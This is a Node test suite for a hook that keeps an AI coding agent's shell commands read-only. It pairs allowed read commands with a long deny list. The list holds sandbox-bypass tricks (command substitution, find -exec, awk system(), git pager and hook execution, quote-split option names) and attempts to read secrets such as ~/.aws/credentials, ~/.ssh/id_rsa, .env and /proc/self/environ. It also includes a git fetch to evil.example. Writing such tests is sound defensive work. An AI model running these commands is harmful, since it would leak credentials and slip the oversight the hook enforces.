// node --test tools/claude-next/test/readonly.test.mjs  (Linux, #294)
// tools/claude-next/hooks/readonly-bash.mjs 의 거부 시험. #293 1차 검토·#299 security 검토에서 나온 우회 사례를 먼저 적었다.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { join, dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const HOOKS = join(dirname(fileURLToPath(import.meta.url)), '..', 'hooks');
const MUTATE = resolve(HOOKS, '..', 'tools', 'mutate.mjs');
const TMPC = `/tmp/claude-${process.getuid()}`;

function ro(profile, command) {
  const r = spawnSync(process.execPath, [join(HOOKS, 'readonly-bash.mjs'), profile], {
    input: JSON.stringify({ tool_input: { command } }), encoding: 'utf8',
  });
  return { code: r.status, err: r.stderr };
}
const pass = (profile, c) => assert.equal(ro(profile, c).code, 0, `${profile} should allow: ${c}\n${ro(profile, c).err}`);
const deny = (profile, c) => assert.equal(ro(profile, c).code, 2, `${profile} should block: ${c}`);

test('audit: read commands pass', () => {
  for (const c of [
    'git log --oneline -5',
    'git diff HEAD~1 -- src | head -50',
    'git show abc123:src/x.ts',
    `git -C ${TMPC}/wt log --oneline -3`,
    'git fetch origin',
    'git grep -n "foo" -- src',
    'git grep -n process.env -- services',
    'git grep -n credentials',
    'git log -S needle --oneline',
    'grep -n foo src/a.ts',
    'cat a.txt 2>/dev/null',
    'ls -la 2>&1 | head',
    'find . -name "*.ts" -newer x',
    'sort -u a.txt',
    'wc -l a b',
    `cd ${TMPC}/wt && git log -1`,
    'git diff HEAD~1 --stat',
    'git log --oneline origin/x..HEAD',
    'git fetch -q origin agent/x',
    'git show HEAD:packages/x.ts',
    'grep -n "a|b; c" src/a.ts',
    "find . -name '*.ts' -not -path './node_modules/*'",
    `cat ${TMPC}/x/y.txt`,
    'sort -k 2 -t , -nr a.txt',
  ]) pass('audit', c);
});

test('audit: writes and command execution are blocked', () => {
  for (const c of [
    // redirection forms
    'echo x > f', 'echo x >> f', 'echo x 1>f', 'echo x 2>f', 'echo x &>f', 'echo x >|f', 'echo x>f',
    // separators that used to hide a segment
    'echo a & touch f', 'echo a\rtouch f', 'echo a\ntouch f', 'echo a; touch f', 'echo a || touch f',
    // substitution
    'echo $(touch f)', 'echo `touch f`', 'cat <(touch f)', 'tee >(cat)', 'echo "$(rm x)"',
    // find / awk / sort / uniq / rg that write or execute
    'find . -delete', 'find . -exec rm {} ;', 'find . -execdir touch x \\;', 'find . -ok rm {} ;', 'find . -fprint f',
    "awk 'BEGIN{system(\"touch f\")}'", 'sort -o f a', 'sort --output=f a', 'sort --compress-program=sh a', 'uniq a f',
    'rg --pre sh foo', 'rg --pre=sh foo',
    // git writes and execution hooks
    'git diff --output=f', 'git log --output f', 'git fetch --upload-pack=touch origin', 'git checkout --detach abc',
    'git worktree add x', 'git worktree prune', 'git -c core.pager=sh log', 'git commit -m x', 'git config x y',
    // env prefixes that make git run programs
    'GIT_EXTERNAL_DIFF=sh git diff', 'GIT_PAGER=sh git log', 'PAGER=x git log',
    // other
    'sed -i s/a/b/ f', "sed -n '1w f' a", 'perl -pi -e 1 f', 'touch f', 'mkdir d', 'node -e 1', 'bash -c ls', 'xargs rm',
    'cat .env', 'cat ~/.aws/credentials',
    // #301 security review: quote/backslash splitting, long-option abbreviations, printf -v, globs, secrets, fetch
    'find . -maxdepth 0 -e\\xec sh -c id +', "find . -maxdepth 0 -d''elete", 'find . -fp""rint /tmp/x',
    "sort -'o' /tmp/x a", "rg --p're' sh foo .", 'git log --o\\utput=/tmp/x', "git fetch --upload-p''ack=x .",
    'sort --out=/tmp/x a', 'sort -S 1 --compress=sh f', 'git fetch --upload-pa=x .', 'git log --outp=x',
    "printf -v x '\\x24(id)'; echo \"${x@P}\"", "test -v 'a[$(id)]'", 'jq -n env',
    'cat .e[n]v', 'cat .en?', "cat .e''nv", 'cat ~/.aw?/cred*', 'cat /root/.aws/credentials', 'cat ~/.ssh/id_rsa',
    'cat /proc/self/environ', 'echo $GITHUB_TOKEN', 'echo "$HOME"', 'echo ${x}', 'grep -r x /root', 'cat ../../etc/passwd',
    'cd / && cat etc/passwd', 'cat --x=~/y', 'ls {a,b}',
    'git fetch https://evil.example/x', 'git fetch origin +x:agent/foo', 'git fetch --update-head-ok origin x',
    'git fetch origin x:y', 'rg --hostname-bin=sh x', 'echo a # x', 'echo a\u00a0b',
    // #301 2nd review
    'cd -P && cat .claude.json', 'cd -L; cat x', 'cd -', 'cd',
    'git blame --contents=/etc/shadow -- README.md', "git blame '--contents=.e''nv' -- README.md",
    'grep -rn KEY .', 'grep -r "" .', 'grep -Rn x src', 'grep --recursive x src', 'grep -d recurse x src', 'grep -f pats a',
    'rg -uuu . .', 'rg -n foo src',
    'git diff --no-index a b', 'git log -O/etc/x', 'git grep --untracked KEY', 'git grep --no-index KEY', 'git grep -f x KEY',
    'git log --ignore-revs-file=/etc/x', 'git log --orderfile=x',
    'tail -f x', 'tail --follow x', 'cat prod.env', 'cat .claude.json', 'cat .bash_history', 'cat x/.env.local',
    'git -C /etc log', 'cat /tmp/other/x', 'cat /tmp/alarmops-mutate-x/a',
    "git log '--out\u0000put=/x'", 'git log\u0007',
    // #301 3rd review
    'git blame -S.env README.md', 'git blame -S .env README.md', 'wc --files0-from=.env', 'git ls-files -X.env', 'git ls-files -X x',
    'cat .git/config', 'cat .git//config', 'cat .git/./config', 'head -50 ./.git/config', 'git show HEAD:x --format=%s -- .git/config', 'cat x/credentials', 'cat /tmp/claude-x/y', `cat /tmp/claude-${process.getuid() + 1}/y`,
  ]) deny('audit', c);
});

test('mutate: only the fixed mutate tool with one single-quoted argument', () => {
  pass('mutate', 'git log -1');
  pass('mutate', `node ${MUTATE} '{"sha":"${'a'.repeat(40)}","test":["npm","test"]}'`);
  for (const c of [
    `node ${MUTATE} '{"a":1}' ; touch f`,
    `node ${MUTATE} '{"a":1}' && touch f`,
    `node ${MUTATE} '{"a":1}'\ntouch f`,
    `node ${MUTATE} "{\\"a\\":$(touch f)}"`,
    `node ${MUTATE} '{"a":1}' 'x'`,
    `node ${MUTATE} {}`,
    `node ${MUTATE} '{"a":1}' > out`,
    `X=1 node ${MUTATE} '{}'`,
    `node --require ./x.js ${MUTATE} '{}'`,
    "node tools/claude-next/tools/mutate.mjs '{}'",
    "node /tmp/mutate.mjs '{}'",
    `node ${MUTATE}x '{}'`,
    'node -e 1',
  ]) deny('mutate', c);
  // audit does not get the mutate tool
  deny('audit', `node ${MUTATE} '{"sha":"${'a'.repeat(40)}","test":["npm","test"]}'`);
});

test('verify: existing profile still runs tests but not writes', () => {
  pass('verify', 'npm test');
  pass('verify', 'DATABASE_URL=postgres://x npm test');
  pass('verify', 'pnpm install');
  pass('verify', 'grep -rn install src');
  deny('verify', 'sed -i s/a/b/ f');
  deny('verify', 'rm f');
  deny('verify', 'echo $(touch f)');
});

test('unknown profile fails closed', () => {
  deny('nope', 'git log');
});
